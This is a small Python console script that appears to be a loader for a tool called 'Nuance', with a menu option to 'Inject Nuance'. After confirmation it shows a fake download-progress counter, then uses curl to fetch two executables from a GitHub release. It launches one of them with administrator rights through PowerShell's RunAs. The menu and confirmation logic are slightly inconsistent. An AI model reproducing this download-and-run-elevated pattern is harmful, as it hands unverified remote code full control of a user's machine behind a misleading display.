from colorama import Fore, Style, init, Back
import os
import time

init(autoreset=True)
print("##################################")
print("| Please use the program wisely! |")
print("| for testing purposes only      |")
print("##################################\n")
print(Fore.GREEN + ">>>")
time.sleep(1.5)

while True:
    os.system("cls")
    print("Select: #>")
    print(Fore.RED + "##########################################")
    print(Fore.RED + "|        1 - Inject Nuance.              |")
    print(Fore.RED + "|              exit (0)                  |")
    print(Fore.RED + "##########################################\n\n")
    console = input(Fore.GREEN + ">>> ")
    time.sleep(0.5)
    print(Fore.WHITE + f'You select "{console}"')
    time.sleep(1)

    if console == "1":
        print("Are you serious?")
        print("y/n")
        choise = input("> ")
        if choise == "Y":
            print("download...")
            for i in range(1, 101):
                print(f'Downloading - {i}%')
                time.sleep(0.01)
                os.system("cls")
            os.system('curl -L -o Nuance.exe "https://github.com/corelocal/NuanceBetaTest/releases/download/untagged-e9e2e974dc8afe8d4a85/Nuance.exe"')
            os.system('curl -L -o NuanceUnlock.exe "https://github.com/corelocal/NuanceBetaTest/releases/download/untagged-5f7c50a66860a670999a/NuanceUnlock.exe"')
            os.system('powershell Start-Process "NuanceUnlock.exe" -Verb RunAs')
        elif choise == "n":
            break
    elif console == "2":
        exit(0)
    else:
        break

                


